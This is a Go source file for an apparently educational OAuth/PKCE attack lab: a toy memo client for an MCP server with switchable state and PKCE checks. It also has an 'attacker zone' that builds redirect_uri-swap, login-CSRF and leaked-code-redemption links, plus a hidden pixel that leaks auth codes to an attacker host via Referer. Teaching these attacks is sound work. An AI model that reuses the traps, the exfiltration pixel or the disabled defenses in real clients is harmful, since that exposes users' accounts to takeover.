// client は、claude.ai のミニ版の擬似クライアント（public client）。
// ブラウザで Keycloak にログインして、MCP サーバーのメモを read_note / write_note で読み書きする。
//
// claude.ai では省けない守りを、ここでは /settings のトグルで切り替えられる。
//   - state を照合しない：戻ってきた state を確かめない（ログイン CSRF を素通し）
//   - PKCE なし        ：code_challenge を付けずにログインする
//   - PKCE を plain     ：code_challenge_method=plain（合言葉をハッシュせず、そのまま送る）
//
// state と code_verifier は、ブラウザには出さず、サーバー側の session（cookie sid → インメモリ）に隠す。
// /callback は、自分で始めたログイン（session に pending がある）でなければ門前払いにする。
// public client なので client_secret は持たない。/token を守るのは PKCE だけ。
package main

import (
	"context"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"html/template"
	"io"
	"log"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"

	"github.com/kou1046/advent2026-mcp-authz/days/12-09-break-pkce/internal/mcpclient"
)

// plain のとき、ログイン要求に乗せる code_challenge（＝plain なので code_verifier と同じ）。
// 「ログや Referer から漏れた合言葉」を演じる固定値。PKCE(RFC 7636) の 43〜128 文字を満たす長さにしてある。
const plainLeakedChallenge = "this-code-challenge-leaked-to-the-attacker-via-logs"

type config struct {
	authorizeURL   string // ブラウザが行くログインの入口（外から見える URL）
	authorizeProbe string // 赤警告の判定用に、コンテナの中（バックチャネル）から叩く authorize の URL
	tokenURL       string // 認可コードをトークンに換える窓口（バックチャネル）
	clientID       string
	redirectURI    string
	scope          string
	mcpURL         string
	attackerPEL    string // /callback に差し込む、攻撃者ホストの画像（Referer 漏れの実演用）
	attackerPage   string // ヘッダーに出す、攻撃者ページへの体験用ショートカット
	attack         string // ページ下部の攻撃者ゾーンに出す罠：steal(①) | csrf(②) | pkce(③) | off
	logoutURL      string // Keycloak の end_session エンドポイント（ブラウザが行く URL）
	postLogout     string // ログアウト後に戻る先（メモ帳のトップ）
}

// settings は、claude.ai では省けない守りのトグル。プロセス全体で1つ持つ（/settings で切り替える）。
type settings struct {
	mu         sync.Mutex
	checkState bool
	pkce       string // "s256" | "plain" | "off"
}

func (s *settings) snapshot() (checkState bool, pkce string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.checkState, s.pkce
}

// session は、ブラウザ1つぶんの状態。state と code_verifier はここにだけ置く。
type session struct {
	pending      bool
	state        string
	codeVerifier string
	pkce         string // このログインを始めたときの PKCE 設定のスナップショット
	checkState   bool   // 同上。state を照合するか
	accessToken  string
	idToken      string
	claims       map[string]any
}

type app struct {
	cfg      config
	settings *settings
	tpl      *template.Template

	mu       sync.Mutex
	sessions map[string]*session
}

func main() {
	var cfg config
	addr := flag.String("addr", ":3000", "listen address")
	flag.StringVar(&cfg.authorizeURL, "authorize-url", "", "Keycloak authorization endpoint as the browser sees it (required)")
	flag.StringVar(&cfg.tokenURL, "token-url", "", "Keycloak token endpoint for the backchannel call (required)")
	flag.StringVar(&cfg.clientID, "client-id", "memo-client", "registered client_id")
	flag.StringVar(&cfg.redirectURI, "redirect-uri", "", "this client's redirect_uri (required)")
	flag.StringVar(&cfg.scope, "scope", "openid", "requested scope")
	flag.StringVar(&cfg.mcpURL, "mcp-url", "", "MCP server URL (required)")
	flag.StringVar(&cfg.attackerPEL, "attacker-pixel", "", "attacker image URL embedded in /callback (Referer leak demo)")
	flag.StringVar(&cfg.attackerPage, "attacker-page", "", "attacker dashboard URL, shown as a demo shortcut in the header")
	// 守りのトグルは起動時に決める（記事の「このコマンドで起動すると前提が整う」に合わせる）。
	// 実行中に /settings で変えることはしない（/settings は表示専用）。
	pkce := flag.String("pkce", "s256", "PKCE the client sends: s256 | plain | off")
	checkState := flag.Bool("check-state", true, "verify the state on /callback")
	flag.StringVar(&cfg.attack, "attack", "steal", "trap shown in the page's attacker zone: steal | csrf | pkce | off")
	flag.Parse()
	switch *pkce {
	case "s256", "plain", "off":
	default:
		log.Fatalf("-pkce must be s256, plain, or off (got %q)", *pkce)
	}
	switch cfg.attack {
	case "steal", "csrf", "pkce", "off":
	default:
		log.Fatalf("-attack must be steal, csrf, pkce, or off (got %q)", cfg.attack)
	}
	for name, v := range map[string]string{"-authorize-url": cfg.authorizeURL, "-token-url": cfg.tokenURL, "-redirect-uri": cfg.redirectURI, "-mcp-url": cfg.mcpURL} {
		if v == "" {
			log.Fatalf("%s is required", name)
		}
	}
	// 赤警告の判定は、authorize をコンテナの中から叩いて試す。token-url の /token を /auth に替えて導く。
	cfg.authorizeProbe = strings.Replace(cfg.tokenURL, "/token", "/auth", 1)
	// ログアウトは Keycloak の end_session へ飛ばす（ブラウザが行く URL）。戻り先はメモ帳のトップ。
	cfg.logoutURL = strings.Replace(cfg.authorizeURL, "/auth", "/logout", 1)
	cfg.postLogout = strings.TrimSuffix(cfg.redirectURI, "/callback")

	a := &app{
		cfg:      cfg,
		settings: &settings{checkState: *checkState, pkce: *pkce},
		tpl:      template.Must(template.New("").Parse(templates)),
		sessions: map[string]*session{},
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/", a.home)
	mux.HandleFunc("/login", a.login)
	mux.HandleFunc("/callback", a.callback)
	mux.HandleFunc("/logout", a.logout)
	mux.HandleFunc("/memos", a.addMemo)
	mux.HandleFunc("/settings", a.settingsPage)

	log.Printf("pseudo-client on %s (client_id=%s, redirect_uri=%s)", *addr, cfg.clientID, cfg.redirectURI)
	log.Fatal(http.ListenAndServe(*addr, mux))
}

// --- session ---

func (a *app) session(w http.ResponseWriter, r *http.Request) (string, *session) {
	a.mu.Lock()
	defer a.mu.Unlock()
	if c, err := r.Cookie("sid"); err == nil {
		if s := a.sessions[c.Value]; s != nil {
			return c.Value, s
		}
	}
	sid := randToken(16)
	s := &session{}
	a.sessions[sid] = s
	http.SetCookie(w, &http.Cookie{Name: "sid", Value: sid, Path: "/", HttpOnly: true, SameSite: http.SameSiteLaxMode})
	return sid, s
}

// --- handlers ---

func (a *app) home(w http.ResponseWriter, r *http.Request) {
	if r.URL.Path != "/" {
		http.NotFound(w, r)
		return
	}
	_, s := a.session(w, r)
	checkState, pkce := a.settings.snapshot()
	data := map[string]any{"Settings": settingsView(checkState, pkce), "LooseRedirect": a.looseRedirect(r.Context())}

	// ページ下部の「攻撃者ゾーン」。-attack で、どの段の罠を出すか切り替える。
	// 攻撃者ページ（別ホスト）が無いときは出さない。
	if a.cfg.attackerPage != "" && a.cfg.attack != "off" {
		data["Attack"] = a.cfg.attack
		switch a.cfg.attack {
		case "steal": // ① redirect_uri を攻撃者の /steal に差し替えた authorize URL。
			q := url.Values{}
			q.Set("response_type", "code")
			q.Set("client_id", a.cfg.clientID)
			q.Set("redirect_uri", a.cfg.attackerPage+"/steal")
			q.Set("scope", a.cfg.scope)
			q.Set("state", "mallory")
			data["StealLink"] = a.cfg.authorizeURL + "?" + q.Encode()
		case "csrf": // ② mallory の未使用コードを取る入口と、罠リンクを作るフォーム。
			q := url.Values{}
			q.Set("response_type", "code")
			q.Set("client_id", a.cfg.clientID)
			q.Set("redirect_uri", a.cfg.redirectURI) // 正規の /callback に戻す（門前払い＝未使用コードが残る）
			q.Set("scope", a.cfg.scope)
			q.Set("state", "mallory")
			q.Set("prompt", "login") // SSO が生きていても必ずログイン画面を出す
			data["MalloryLogin"] = a.cfg.authorizeURL + "?" + q.Encode()
			data["TrapAction"] = a.cfg.attackerPage + "/trap" // 取ったコードで罠リンクを作る（攻撃者ページ）
		case "pkce": // ③ 漏れた未使用コードを /token へ。漏洩を模すヘルパー＋投げるフォーム。
			data["RedeemAction"] = a.cfg.attackerPage + "/redeem"
			data["LegitCallback"] = a.cfg.redirectURI
			data["LeakPkce"] = pkce
			// 「漏れたコード」を作る authorize リンク。alice として直接始めるので /callback で門前払い＝未使用で残る。
			// クライアントの PKCE 設定に合わせて challenge を付ける（＝alice の本物のログインが出すはずのコードを模す）。
			q := url.Values{}
			q.Set("response_type", "code")
			q.Set("client_id", a.cfg.clientID)
			q.Set("redirect_uri", a.cfg.redirectURI)
			q.Set("scope", a.cfg.scope)
			q.Set("state", "alice")
			q.Set("prompt", "login")
			switch pkce {
			case "plain":
				// plain は code_challenge＝code_verifier。合言葉がログ/Referer から漏れた前提で、そのまま見せる。
				v := plainLeakedChallenge
				q.Set("code_challenge_method", "plain")
				q.Set("code_challenge", v)
				data["LeakedVerifier"] = v
			case "s256":
				// S256 は verifier を伏せる（攻撃者は challenge しか見られない＝戻せない）。
				v := randToken(48)
				sum := sha256.Sum256([]byte(v))
				q.Set("code_challenge_method", "S256")
				q.Set("code_challenge", base64.RawURLEncoding.EncodeToString(sum[:]))
			}
			data["LeakLink"] = a.cfg.authorizeURL + "?" + q.Encode()
		}
	}

	if s.accessToken != "" {
		data["LoggedIn"] = true
		data["User"] = username(s.claims)
		data["Sub"] = short(sub(s.claims))
		res, err := mcpclient.Call(r.Context(), a.cfg.mcpURL, s.accessToken, "read_note", map[string]any{})
		if err != nil {
			data["Error"] = err.Error()
		} else if res.IsError {
			data["Error"] = res.Text
		} else {
			var out struct {
				Notes []struct {
					ID    string `json:"id"`
					Title string `json:"title"`
					Body  string `json:"body"`
				} `json:"notes"`
			}
			json.Unmarshal(res.Struct, &out)
			data["Notes"] = out.Notes
		}
	}
	a.render(w, "home", data)
}

func (a *app) login(w http.ResponseWriter, r *http.Request) {
	_, s := a.session(w, r)
	checkState, pkce := a.settings.snapshot()

	s.pending = true
	s.checkState = checkState
	s.pkce = pkce
	s.state = randToken(16)
	s.codeVerifier = ""

	q := url.Values{}
	q.Set("response_type", "code")
	q.Set("client_id", a.cfg.clientID)
	q.Set("redirect_uri", a.cfg.redirectURI)
	q.Set("scope", a.cfg.scope)
	q.Set("state", s.state)
	if pkce != "off" {
		s.codeVerifier = randToken(48)
		q.Set("code_challenge_method", strings.ToUpper(pkce))
		if pkce == "plain" {
			q.Set("code_challenge", s.codeVerifier)
		} else {
			sum := sha256.Sum256([]byte(s.codeVerifier))
			q.Set("code_challenge", base64.RawURLEncoding.EncodeToString(sum[:]))
		}
	}
	http.Redirect(w, r, a.cfg.authorizeURL+"?"+q.Encode(), http.StatusFound)
}

func (a *app) callback(w http.ResponseWriter, r *http.Request) {
	_, s := a.session(w, r)
	code := r.URL.Query().Get("code")

	// 門前払い：自分で始めたログインでなければ受けない（＝ここでは /token に行かず、コードは未使用のまま）。
	if !s.pending {
		// 認可サーバーが error を返して戻ってきたとき（例：PKCE 必須なのに plain で来た）は、
		// 門前払いより先に、その中身を見せる（入口で断られたことが分かるように）。
		if e := r.URL.Query().Get("error"); e != "" {
			a.render(w, "notice", map[string]any{"Title": "認可サーバーがエラーを返しました", "Msg": e + "：" + r.URL.Query().Get("error_description")})
			return
		}
		data := map[string]any{"Title": "心当たりのないコールバック", "Msg": "このブラウザは、ここからログインを始めていません。門前払いします。"}
		if code != "" {
			// このコードは使われず未使用のまま。体験用に、攻撃者ページの罠作成（/trap）へそのまま渡せるようにする。
			data["Msg"] = "このブラウザは、ここからログインを始めていません。門前払いします（この認可コードは使われず、未使用のまま残ります）。"
			data["Code"] = code
			if a.cfg.attackerPage != "" {
				data["TrapURL"] = a.cfg.attackerPage + "/trap?code=" + url.QueryEscape(code)
			}
			// この画面の URL には code が乗ったまま。Referrer-Policy をゆるめて攻撃者ホストの画像を踏ませると、
			// Referer に /callback?code=… が丸ごと乗って攻撃者のサーバーログに記録される（＝門前払いしても漏れている）。
			if a.cfg.attackerPEL != "" {
				w.Header().Set("Referrer-Policy", "unsafe-url")
				pixel := a.cfg.attackerPEL
				// plain のときは、challenge（＝verifier）も /auth 側で漏れたとして、pixel に一緒に乗せる。
				// S256 のときは乗せない（challenge はハッシュで、漏れても verifier には戻せない）。
				if _, pkce := a.settings.snapshot(); pkce == "plain" {
					pixel += "?cc=" + url.QueryEscape(plainLeakedChallenge)
				}
				data["AttackerPixel"] = pixel
				data["RefererLeak"] = true
			}
		}
		a.render(w, "notice", data)
		return
	}
	s.pending = false

	if e := r.URL.Query().Get("error"); e != "" {
		a.render(w, "notice", map[string]any{"Title": "認可サーバーがエラーを返しました", "Msg": e + "：" + r.URL.Query().Get("error_description")})
		return
	}
	if code == "" {
		a.render(w, "notice", map[string]any{"Title": "コードがありません", "Msg": "code が付いていません。"})
		return
	}

	// state の照合。見ない設定だと、他人のログインの続きでもそのまま受け取ってしまう（ログイン CSRF）。
	if s.checkState && r.URL.Query().Get("state") != s.state {
		a.render(w, "notice", map[string]any{"Title": "state が合いません", "Msg": "自分が始めたログインの続きではなさそうなので、止めました。"})
		return
	}

	// 認可コードをトークンに換える。public client なので secret はない。PKCE ありなら code_verifier を出す。
	form := url.Values{}
	form.Set("grant_type", "authorization_code")
	form.Set("code", code)
	form.Set("redirect_uri", a.cfg.redirectURI)
	form.Set("client_id", a.cfg.clientID)
	if s.pkce != "off" {
		form.Set("code_verifier", s.codeVerifier)
	}
	tok, body, err := postToken(r.Context(), a.cfg.tokenURL, form)
	if err != nil {
		a.render(w, "notice", map[string]any{"Title": "/token で止まりました", "Msg": err.Error(), "Body": body})
		return
	}
	s.accessToken = tok.AccessToken
	s.idToken = tok.IDToken
	s.claims = peekClaims(tok.AccessToken)

	// ③ のための細工：Referrer-Policy をゆるくして、攻撃者ホストの画像を踏ませる（Referer に code が乗る）。
	w.Header().Set("Referrer-Policy", "unsafe-url")
	a.render(w, "loggedin", map[string]any{"AttackerPixel": a.cfg.attackerPEL})
}

func (a *app) logout(w http.ResponseWriter, r *http.Request) {
	sid, s := a.session(w, r)
	idToken := s.idToken
	a.mu.Lock()
	a.sessions[sid] = &session{}
	a.mu.Unlock()

	// クライアント側の session を消すだけだと、Keycloak の SSO セッションが残って即ログインし直せてしまう。
	// Keycloak の end_session に id_token_hint を付けて飛ばし、SSO セッションごと切る（RP-initiated logout）。
	if idToken != "" && a.cfg.logoutURL != "" {
		q := url.Values{}
		q.Set("id_token_hint", idToken)
		q.Set("post_logout_redirect_uri", a.cfg.postLogout)
		http.Redirect(w, r, a.cfg.logoutURL+"?"+q.Encode(), http.StatusFound)
		return
	}
	http.Redirect(w, r, "/", http.StatusFound)
}

func (a *app) addMemo(w http.ResponseWriter, r *http.Request) {
	_, s := a.session(w, r)
	if s.accessToken == "" {
		http.Redirect(w, r, "/", http.StatusFound)
		return
	}
	r.ParseForm()
	args := map[string]any{"title": r.FormValue("title"), "body": r.FormValue("body")}
	if _, err := mcpclient.Call(r.Context(), a.cfg.mcpURL, s.accessToken, "write_note", args); err != nil {
		a.render(w, "notice", map[string]any{"Title": "メモを書けませんでした", "Msg": err.Error()})
		return
	}
	http.Redirect(w, r, "/", http.StatusFound)
}

// settingsPage は、いま効いている守りを見せるだけ（表示専用）。
// トグルは起動コマンドで決めるので、ここから変えることはしない。
func (a *app) settingsPage(w http.ResponseWriter, r *http.Request) {
	checkState, pkce := a.settings.snapshot()
	a.render(w, "settings", map[string]any{
		"NoState":   !checkState,
		"PkceOff":   pkce == "off",
		"PkcePlain": pkce == "plain",
		"Settings":  settingsView(checkState, pkce),
	})
}

// looseRedirect は、認可サーバーが redirect_uri を甘く見ていないかを、サーバー側から1回試す。
// デタラメな別ホストの redirect_uri で authorize を叩き、弾かれなければ（ログイン画面まで通れば）ワイルドカード登録とみなす。
// 完全一致なら Keycloak は 400（Invalid parameter: redirect_uri）で断る。
func (a *app) looseRedirect(ctx context.Context) bool {
	q := url.Values{}
	q.Set("response_type", "code")
	q.Set("client_id", a.cfg.clientID)
	q.Set("redirect_uri", "http://probe.invalid/cb")
	q.Set("scope", a.cfg.scope)
	q.Set("state", "probe")
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, a.cfg.authorizeProbe+"?"+q.Encode(), nil)
	if err != nil {
		return false
	}
	// リダイレクトは追わない。断られたか（4xx）、受け入れられたか（2xx/3xx）だけを見る。
	client := &http.Client{Timeout: 5 * time.Second, CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()
	io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<16))
	return resp.StatusCode < 400
}

// --- helpers ---

type tokenResponse struct {
	AccessToken string `json:"access_token"`
	IDToken     string `json:"id_token"`
	TokenType   string `json:"token_type"`
}

// postToken は /token を叩く。2xx でなければ、本文を添えてエラーにする（「止まった」ことを見せるため）。
func postToken(ctx context.Context, tokenURL string, form url.Values) (*tokenResponse, string, error) {
	req, _ := http.NewRequestWithContext(ctx, http.MethodPost, tokenURL, strings.NewReader(form.Encode()))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := (&http.Client{Timeout: 10 * time.Second}).Do(req)
	if err != nil {
		return nil, "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	if resp.StatusCode/100 != 2 {
		return nil, string(raw), fmt.Errorf("token endpoint returned %s", resp.Status)
	}
	var tr tokenResponse
	if err := json.Unmarshal(raw, &tr); err != nil {
		return nil, string(raw), err
	}
	return &tr, string(raw), nil
}

func (a *app) render(w http.ResponseWriter, name string, data any) {
	// ヘッダーの体験用ショートカットは全ページ共通なので、ここでまとめて差し込む。
	if m, ok := data.(map[string]any); ok {
		if _, exists := m["AttackerPage"]; !exists {
			m["AttackerPage"] = a.cfg.attackerPage
		}
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	if err := a.tpl.ExecuteTemplate(w, name, data); err != nil {
		log.Printf("template %s: %v", name, err)
	}
}

func settingsView(checkState bool, pkce string) string {
	state := "state を照合する"
	if !checkState {
		state = "state を照合しない"
	}
	p := map[string]string{"s256": "PKCE あり（S256）", "plain": "PKCE あり（plain）", "off": "PKCE なし"}[pkce]
	return state + " ／ " + p
}

func randToken(n int) string {
	b := make([]byte, n)
	rand.Read(b)
	return hex.EncodeToString(b)
}

func peekClaims(token string) map[string]any {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return nil
	}
	payload, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return nil
	}
	var m map[string]any
	json.Unmarshal(payload, &m)
	return m
}

func username(claims map[string]any) string {
	if s, _ := claims["preferred_username"].(string); s != "" {
		return s
	}
	return "(不明)"
}

func sub(claims map[string]any) string {
	s, _ := claims["sub"].(string)
	return s
}

func short(s string) string {
	if len(s) > 8 {
		return s[:8] + "…"
	}
	return s
}

const templates = `
{{define "head"}}<!doctype html><html lang="ja"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>メモ帳（擬似クライアント）</title>
<style>
 body{font-family:system-ui,sans-serif;max-width:640px;margin:2rem auto;padding:0 1rem;line-height:1.7;color:#222}
 header{display:flex;justify-content:space-between;align-items:baseline;border-bottom:1px solid #ddd;padding-bottom:.5rem}
 h1{font-size:1.2rem;margin:0}
 a{color:#1a5fb4}
 .muted{color:#888;font-size:.85rem}
 ul{padding-left:1.2rem}
 form.add{display:flex;gap:.5rem;margin-top:1rem}
 form.add input{flex:1;padding:.4rem}
 .btn{display:inline-block;padding:.4rem .8rem;background:#1a5fb4;color:#fff;border:none;border-radius:4px;text-decoration:none;cursor:pointer}
 pre{background:#f6f6f6;padding:.6rem;border-radius:4px;overflow:auto;font-size:.8rem}
 .bar{background:#f0f4fa;border:1px solid #d7e2f0;border-radius:4px;padding:.3rem .6rem;font-size:.85rem}
 .warn{background:#fdecea;border:1px solid #c62828;color:#c62828;border-radius:4px;padding:.5rem .7rem;font-weight:bold;margin-top:.6rem}
 .attacker-zone{margin-top:2.5rem;border:2px dashed #c62828;border-radius:8px;padding:.8rem 1rem;background:repeating-linear-gradient(45deg,#fff,#fff 10px,#fdecea 10px,#fdecea 20px)}
 .attacker-zone h3{margin:.2rem 0;color:#c62828;font-size:.95rem}
 .attacker-zone .gift{display:inline-block;margin:.4rem 0;padding:.5rem .9rem;background:#fff;border:1px solid #c62828;border-radius:6px;font-weight:bold;text-decoration:none;color:#1a5fb4}
</style></head><body>
<header><h1>📝 メモ帳</h1><span class="muted">{{if .AttackerPage}}<a href="{{.AttackerPage}}">🎭 攻撃者ページ</a> ・ {{end}}<a href="/settings">⚙ 設定</a></span></header>
{{if .Settings}}<div class="bar">設定：{{.Settings}}</div>{{end}}
{{if .LooseRedirect}}<p class="warn">⚠ redirect_uri がワイルドカード登録になっています。認可サーバーが戻り先を検証しないので、攻撃者が差し替えたリンクを踏むと、認可コードと state がそのまま攻撃者に盗まれます。</p>{{end}}
{{end}}

{{define "foot"}}</body></html>{{end}}

{{define "home"}}{{template "head" .}}
{{if .LoggedIn}}
  <p>ログイン中：<b>{{.User}}</b> <span class="muted">(sub: {{.Sub}})</span> &nbsp; <a href="/logout">ログアウト</a></p>
  {{if .Error}}<p class="muted">メモを読めませんでした：{{.Error}}</p>{{end}}
  <ul>{{range .Notes}}<li><b>{{.Title}}</b> — {{.Body}} <span class="muted">({{.ID}})</span></li>{{else}}<li class="muted">まだメモはありません</li>{{end}}</ul>
  <form class="add" method="post" action="/memos">
    <input name="title" placeholder="タイトル" required>
    <input name="body" placeholder="本文">
    <button class="btn" type="submit">追加</button>
  </form>
{{else}}
  <p>まだログインしていません。</p>
  <p><a class="btn" href="/login">ログイン</a></p>
{{end}}
{{if .Attack}}
<div class="attacker-zone">
  <h3>🎭 ここから下は、攻撃者がページに仕込んだ罠（デモ用）</h3>
  {{if eq .Attack "steal"}}
    <p class="muted"><b>① redirect_uri 差し替え</b>。踏むとログインを経て攻撃者の /steal に着地します。</p>
    <p><a class="gift" href="{{.StealLink}}">🎁 プレゼントを受け取る</a></p>
    <p class="muted">（実体：redirect_uri を攻撃者の /steal に差し替えたログイン URL。完全一致なら弾かれ、ワイルドカードなら認可コードが攻撃者に届きます）</p>
  {{else if eq .Attack "csrf"}}
    <p class="muted"><b>② ログイン CSRF</b>。攻撃者 mallory が<u>自分の</u>使い捨て認可コードを1枚用意し、それを被害者 alice に押し付けて、alice のメモ帳を mallory 名義でログインさせます。</p>
    <p><b>手順1：mallory のコードを用意する</b>（攻撃者のブラウザ＝<u>シークレットウィンドウ</u>で）</p>
    <p class="muted">被害者 alice とは別ウィンドウにしないと、Keycloak の SSO セッションが混ざって alice 側が勝手にログインしてしまいます。必ずシークレット（新規プライベート）ウィンドウで。</p>
    <p><a class="gift" href="{{.MalloryLogin}}">mallory でログインしてコードを作る</a></p>
    <p class="muted">このリンクは「ログイン」ボタンを通さず直接ログインを始めるので、戻り先の /callback で <b>「心当たりのないコールバック」と門前払い</b>されます。これは<b>想定どおり</b>で、コードが<b>未使用のまま残る</b>のが狙いです。その画面に出る <b>「この認可コードで罠を作る」ボタン</b>に進んでください。</p>
    <details><summary class="muted">うまくいかないとき：コードを手で貼る</summary>
      <form method="get" action="{{.TrapAction}}">
        <p>門前払い画面の code を貼って：<input name="code" placeholder="mallory の認可コード" style="width:55%"> <button class="gift" type="submit">罠リンクを作る</button></p>
      </form>
    </details>
    <p class="muted"><b>手順2：被害者がかかる</b> — メモ帳で「ログイン」を押して<b>放置</b>（pending を立てる）→ 作った罠リンクを<b>同じブラウザ</b>で開くと、state を見ない設定だと受理され、mallory 名義でログインします。</p>
  {{else if eq .Attack "pkce"}}
    <p class="muted"><b>③ 漏れたコードを /token へ</b>。漏れた<u>未使用</u>の認可コードを、直接トークンに換えにいきます。</p>
    <p><b>手順1：漏洩を模す</b> <a class="gift" href="{{.LeakLink}}">alice の未使用コードを作る</a></p>
    <p class="muted">alice として直接ログインを始めると /callback で門前払いされ、<b>コードが未使用のまま残ります</b>（＝ログや Referer から漏れた1枚を模しています。認可コードは1回限りの消費なので、本物のログインで使われたコードは流用できません）。その画面の code を下に貼ってください。{{if .LeakedVerifier}}<br>いまは PKCE=plain なので、合言葉（code_challenge）がそのまま漏れます：<code>{{.LeakedVerifier}}</code>（これが code_verifier に使えます）。{{end}}</p>
    <form method="post" action="{{.RedeemAction}}">
      <p><b>手順2：</b><textarea name="code" rows="2" placeholder="漏れた認可コード" style="width:100%;box-sizing:border-box"></textarea></p>
      <input type="hidden" name="redirect_uri" value="{{.LegitCallback}}">
      {{if .LeakedVerifier}}<p>code_verifier（漏れた合言葉）：<input name="code_verifier" value="{{.LeakedVerifier}}" style="width:60%"></p>{{end}}
      <p><button class="gift" type="submit">/token へ送る</button></p>
    </form>
    <p class="muted">{{if eq .LeakPkce "off"}}PKCE なしなので、そのまま通ってメモが読まれます（段4）。{{else if eq .LeakPkce "plain"}}plain なので、見えた合言葉を verifier にして通せます（段5の足掻き）。止めるのは Keycloak の S256 必須：<code>PKCE_REQUIRED=1 make kc</code>。{{else}}S256 なので、verifier を持たない攻撃者はここで弾かれます（段5）。{{end}}</p>
  {{end}}
</div>
{{end}}
{{template "foot" .}}{{end}}

{{define "settings"}}{{template "head" .}}
  <h2>⚙ 設定</h2>
  <p class="muted">claude.ai では省けない守りを、ここでは起動コマンドで切り替えます。いま効いているのは次のとおりです（表示専用）。</p>
  <ul>
    <li>state を照合する：<b>{{if .NoState}}しない（NO_STATE=1）{{else}}する{{end}}</b></li>
    <li>PKCE：<b>{{if .PkceOff}}なし（PKCE=off）{{else if .PkcePlain}}plain（PKCE=plain）{{else}}あり・S256{{end}}</b></li>
  </ul>
  <pre># 起動コマンドで切り替える（例）
NO_STATE=1 make up     # state を照合しない
PKCE=off   make up     # PKCE なし
PKCE=plain make up     # PKCE を plain にする</pre>
  <p><a href="/">← メモ帳へ</a></p>
{{template "foot" .}}{{end}}

{{define "notice"}}{{template "head" .}}
  <h2>{{.Title}}</h2>
  <p>{{.Msg}}</p>
  {{if .Body}}<pre>{{.Body}}</pre>{{end}}
  {{if .Code}}<p class="muted">拾った認可コード（未使用）：<code>{{.Code}}</code> <button class="btn" data-copy="{{.Code}}" onclick="navigator.clipboard.writeText(this.dataset.copy)">コピー</button></p>{{end}}
  {{if .RefererLeak}}<p class="warn">⚠ この画面を開いた時点で、URL に乗った code が <code>Referer</code> 経由で攻撃者に渡りました（Referrer-Policy をゆるめ、攻撃者ホストの画像を1枚踏んでいます）。門前払いしても、code は既に漏れています。{{if .AttackerPage}}<br><a href="{{.AttackerPage}}">🎭 攻撃者の収集ログを見る</a>（この code が <code>referer</code> 行で並んでいます）。{{end}} <code>make logs</code> の attacker 行にも出ます。</p>{{end}}
  {{if .TrapURL}}<p><a class="btn" href="{{.TrapURL}}">この認可コードで罠を作る（攻撃者ページ・体験用）</a></p>{{end}}
  <p><a href="/">← メモ帳へ</a></p>
  {{if .AttackerPixel}}<img src="{{.AttackerPixel}}" alt="" width="1" height="1">{{end}}
{{template "foot" .}}{{end}}

{{define "loggedin"}}{{template "head" .}}
  <h2>ログインしました</h2>
  <p><a href="/">← メモ帳へ</a></p>
  {{if .AttackerPixel}}<img src="{{.AttackerPixel}}" alt="" width="1" height="1">{{end}}
{{template "foot" .}}{{end}}
`
